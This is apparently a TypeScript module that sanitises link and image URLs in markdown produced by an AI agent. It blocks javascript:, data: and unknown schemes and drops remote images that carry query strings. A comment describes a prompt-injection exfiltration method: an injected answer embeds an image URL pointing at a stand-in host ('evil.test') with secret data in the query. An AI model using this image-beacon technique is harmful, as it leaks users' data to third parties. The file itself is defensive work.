// Copyright © 2026 Idemir Dias Coelho.
// Licensed under the Nexus Community License 1.0.
// See LICENSE for details.
// Commercial use requires a separate license.

// Allowlist of URL schemes for markdown rendered from agent output.
const ALLOWED_SCHEMES = new Set(["http", "https", "mailto", "tel", "vault", "kb"]);

/**
 * ReactMarkdown urlTransform. Allows http(s), mailto, tel, `vault:` / `kb:` and
 * relative / anchor / query links; anything else (javascript:, data:, file:, blob:,
 * unknown schemes) becomes "".
 */
export function safeUrlTransform(url: string, key?: string): string {
  if (key === "src" && isExfilImage(url)) return "";
  return baseTransform(url);
}

function baseTransform(url: string): string {
  // Browsers ignore tabs/newlines/control chars and spaces when parsing the scheme
  // ("java\tscript:" is still javascript:), so detect the scheme on a cleaned copy.
  // eslint-disable-next-line no-control-regex
  const cleaned = url.replace(/[\u0000-\u0020\u007f-\u009f\u200b-\u200f\u2028\u2029\ufeff]/g, "");
  const colon = cleaned.indexOf(":");
  const firstDelim = cleaned.search(/[/?#]/);
  // No colon, or a path/query/fragment delimiter comes first → relative URL.
  if (colon === -1 || (firstDelim !== -1 && firstDelim < colon)) return url;
  return ALLOWED_SCHEMES.has(cleaned.slice(0, colon).toLowerCase()) ? url : "";
}

/**
 * Anti-exfiltration: an image src is fetched automatically on render, so a prompt-injected
 * answer can leak data with `![x](https://evil.test/p.png?d=SECRET)`. Remote images that
 * carry a query string or fragment (the data channel) are dropped; plain remote images and
 * relative / vault images still render.
 */
export function isExfilImage(url: string): boolean {
  const cleaned = url.replace(/[\u0000-\u0020\u007f-\u009f\u200b-\u200f\u2028\u2029\ufeff]/g, "");
  const remote = /^(https?:)?\/\//i.test(cleaned);
  return remote && /[?#]/.test(cleaned);
}
